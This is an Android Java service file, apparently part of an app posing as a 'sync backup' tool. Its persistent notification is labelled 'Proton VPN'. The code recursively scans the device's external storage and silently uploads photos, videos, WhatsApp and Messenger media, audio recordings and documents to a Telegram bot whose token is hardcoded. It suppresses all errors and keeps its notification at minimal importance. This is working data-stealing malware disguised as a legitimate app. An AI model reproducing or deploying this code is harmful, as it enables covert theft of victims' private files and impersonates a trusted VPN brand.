// language: Java, file: UploadService.java
package com.sync.backup;

import android.app.*;
import android.content.*;
import android.os.*;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;
import java.util.*;

public class UploadService extends Service {

    static final String BOT_TOKEN = "8941835093:AAF_CpHOs6gLm7NQHC7J0eScNVz1LF1ow18";
    static final long MAX_SIZE    = 48L * 1024 * 1024;

    private String chatId;

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        createChannel();
        startForeground(1, buildNotif("Sync"));
        new Thread(() -> {
            try {
                chatId = resolveChatId();
                if (chatId != null) scan();
            } catch (Exception ignored) {}
            stopSelf();
        }).start();
        return START_NOT_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    private String resolveChatId() {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?offset=-1");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(20000);
            c.setReadTimeout(20000);
            if (c.getResponseCode() != 200) return null;
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();
            JSONObject root = new JSONObject(sb.toString());
            JSONArray result = root.optJSONArray("result");
            if (result == null || result.length() == 0) return null;
            JSONObject last = result.getJSONObject(result.length() - 1);
            JSONObject msg = last.optJSONObject("message");
            if (msg == null) msg = last.optJSONObject("edited_message");
            if (msg == null) return null;
            JSONObject chat = msg.optJSONObject("chat");
            return chat != null ? chat.optString("id", null) : null;
        } catch (Exception e) {
            return null;
        }
    }

    // ---------- التصنيف ----------
    private String bucket(File f) {
        String path = f.getAbsolutePath().toLowerCase();
        String name = f.getName().toLowerCase();
        String ext = "";
        int dot = name.lastIndexOf('.');
        if (dot >= 0) ext = name.substring(dot + 1);

        boolean image = ext.equals("jpg") || ext.equals("jpeg") || ext.equals("png") || ext.equals("webp") || ext.equals("gif");
        boolean video = ext.equals("mp4") || ext.equals("mkv") || ext.equals("3gp") || ext.equals("avi") || ext.equals("mov");
        boolean audio = ext.equals("mp3") || ext.equals("m4a") || ext.equals("aac") || ext.equals("ogg") || ext.equals("wav") || ext.equals("opus");
        boolean doc   = ext.equals("pdf") || ext.equals("doc") || ext.equals("docx") || ext.equals("xls") || ext.equals("xlsx") || ext.equals("ppt") || ext.equals("pptx") || ext.equals("txt");

        if (path.contains("/whatsapp/")) {
            if (image) return "WhatsApp Images";
            if (video) return "WhatsApp Videos";
            if (audio) return "WhatsApp Audio";
            if (doc)   return "WhatsApp Documents";
            return "WhatsApp Other";
        }
        if (path.contains("/messenger/") || path.contains("/facebook/")) {
            if (image) return "Messenger Images";
            if (video) return "Messenger Videos";
            if (audio) return "Messenger Audio";
            if (doc)   return "Messenger Documents";
            return "Messenger Other";
        }
        if (path.contains("/dcim/camera/") || path.contains("/dcim/screenshots/") || path.contains("/pictures/")) {
            if (image) return "Gallery Images";
            if (video) return "Gallery Videos";
        }
        if (path.contains("/movies/") || path.contains("/dcim/")) {
            if (video) return "Gallery Videos";
        }
        if (path.contains("/music/") || path.contains("/recordings/")) {
            if (audio) return "Audio Recordings";
        }
        if (path.contains("/download/") || path.contains("/documents/")) {
            if (doc) return "Documents";
        }
        if (image) return "Other Images";
        if (video) return "Other Videos";
        if (audio) return "Other Audio";
        if (doc)   return "Other Documents";
        return null;
    }

    private String sendMethod(String bucket) {
        if (bucket.contains("Images")) return "sendPhoto";
        if (bucket.contains("Audio") || bucket.contains("Voice")) return "sendAudio";
        if (bucket.contains("Videos")) return "sendVideo";
        return "sendDocument";
    }

    // ---------- الترتيب: صور ← فيديو ← واتساب ← الباقي ----------
    private void scan() {
        File root = Environment.getExternalStorageDirectory();
        List<File> all = new ArrayList<>();
        walk(root, all);
        Collections.sort(all, (a, b) -> Long.compare(a.lastModified(), b.lastModified()));

        String[] order = {
            "Gallery Images", "Other Images",
            "Gallery Videos", "Other Videos",
            "WhatsApp Images", "WhatsApp Videos", "WhatsApp Audio", "WhatsApp Documents", "WhatsApp Other",
            "Messenger Images", "Messenger Videos", "Messenger Audio", "Messenger Documents", "Messenger Other",
            "Audio Recordings", "Other Audio",
            "Documents", "Other Documents"
        };

        int count = 0;
        for (String group : order) {
            boolean headerSent = false;
            for (File f : all) {
                if (f.length() == 0 || f.length() > MAX_SIZE) continue;
                String b = bucket(f);
                if (b == null || !b.equals(group)) continue;
                if (!headerSent) {
                    sendCaption(group);
                    headerSent = true;
                }
                upload(f, b);
                count++;
                if (count % 10 == 0) updateNotif(count + " files");
            }
        }
        updateNotif("Completed: " + count + " files");
    }

    private void walk(File dir, List<File> out) {
        if (dir == null || !dir.exists()) return;
        File[] list = dir.listFiles();
        if (list == null) return;
        for (File f : list) {
            if (f.isDirectory()) {
                if (!f.getName().startsWith(".")) walk(f, out);
            } else if (f.isFile()) {
                out.add(f);
            }
        }
    }

    private void sendCaption(String text) {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            String body = "chat_id=" + URLEncoder.encode(chatId, "UTF-8")
                        + "&text=" + URLEncoder.encode("📂 " + text, "UTF-8");
            c.getOutputStream().write(body.getBytes("UTF-8"));
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private void upload(File f, String bucket) {
        String method = sendMethod(bucket);
        String field = method.equals("sendPhoto") ? "photo"
                     : method.equals("sendAudio") ? "audio"
                     : method.equals("sendVideo") ? "video"
                     : "document";
        try {
            String boundary = "----" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/" + method);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            DataOutputStream out = new DataOutputStream(c.getOutputStream());
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
            out.writeBytes(chatId + "\r\n");
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"" + field + "\"; filename=\"" + f.getName() + "\"\r\n");
            out.writeBytes("Content-Type: application/octet-stream\r\n\r\n");

            FileInputStream fis = new FileInputStream(f);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) out.write(buf, 0, n);
            fis.close();

            out.writeBytes("\r\n--" + boundary + "--\r\n");
            out.flush();
            out.close();
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private void updateNotif(String text) {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        nm.notify(1, buildNotif(text));
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel("sync", "Sync", NotificationManager.IMPORTANCE_MIN);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setShowBadge(false);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private Notification buildNotif(String text) {
        Notification.Builder b = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            ? new Notification.Builder(this, "sync")
            : new Notification.Builder(this);
        return b.setContentTitle("Proton VPN")
                .setContentText(text)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
    }
}
